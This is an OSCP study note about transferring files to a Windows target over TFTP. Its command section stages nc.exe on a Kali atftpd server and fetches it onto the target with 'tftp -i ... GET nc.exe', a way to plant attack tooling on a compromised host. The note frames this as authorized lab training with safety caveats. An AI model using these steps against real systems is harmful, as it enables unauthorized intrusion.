---
title: "TFTP Transfers — OSCP Study Summary"
clip: pwk-077
tags:
  - oscp/pwk-video
  - oscp/tftp-transfers
---
# TFTP Transfers — OSCP Study Summary

[← File Transfers](076%20-%20File%20Transfers%20%E2%80%94%20Limited%20Shell%20Constraints.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [FTP Transfers →](078%20-%20FTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md)

**Search tags:** #oscp/clip/pwk-077 #oscp/bok/information-gathering/active #oscp/tftp-transfers

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- TFTP can move a file through a basic Windows shell because its client is non-interactive; the target must have the client enabled and reach Kali over UDP/69.
- Stage the intended file in the TFTP root, start `atftpd`, fetch it with `tftp -i ... GET ...`, and confirm the transfer result and destination file.
- TFTP has no authentication or encryption in this workflow. Restrict it to an authorized isolated lab and serve only the required file; file transfer is supporting practice, not a standalone BOK objective.

## Interpretation

- `-i` selects binary mode in the Windows TFTP client so executable bytes are transferred without text conversion.
- A successful transfer message and expected file size show bytes arrived; compare a hash when possible before trusting or executing the file.
- TFTP uses UDP/69 and may be blocked by firewalls. A timeout can indicate reachability or service issues rather than a bad filename alone.

## Exam workflow

1. In an isolated authorized lab, confirm the Windows target has the TFTP client and can reach Kali over UDP/69.
2. Create a dedicated server root, place only the intended file there, and start `atftpd` on UDP/69.
3. From Windows, use binary mode and `GET` to download the named file from the Kali address.
4. Check the transfer result, then use `dir` and a hash/size check to verify the destination.
5. If it fails, check client availability, server root/filename, UDP/69 reachability, and firewall rules. Stop the temporary server when finished.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

```bash
# Kali lab server: stage only the needed file, then serve this directory on UDP/69.
mkdir -p /tmp/tftp-root
cp /usr/share/windows-binaries/nc.exe /tmp/tftp-root/
sudo atftpd --daemon --port 69 /tmp/tftp-root
```

On the authorized Windows lab target:

```cmd
tftp -i 192.0.2.10 GET nc.exe
dir nc.exe
```

Replace `192.0.2.10` with the Kali lab address. `nc.exe` and the legacy Kali source path are lesson examples; confirm the file exists and stage only approved content. TFTP is unauthenticated and unencrypted, so do not expose this server to untrusted networks.


## References

- [OffSec Body of Knowledge](https://help.offsec.com/hc/en-us/articles/38543335188756-OSCP-Body-of-knowledge)
- [Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)
- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← File Transfers](076%20-%20File%20Transfers%20%E2%80%94%20Limited%20Shell%20Constraints.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [FTP Transfers →](078%20-%20FTP%20Transfers%20%E2%80%94%20OSCP%20Study%20Summary.md)
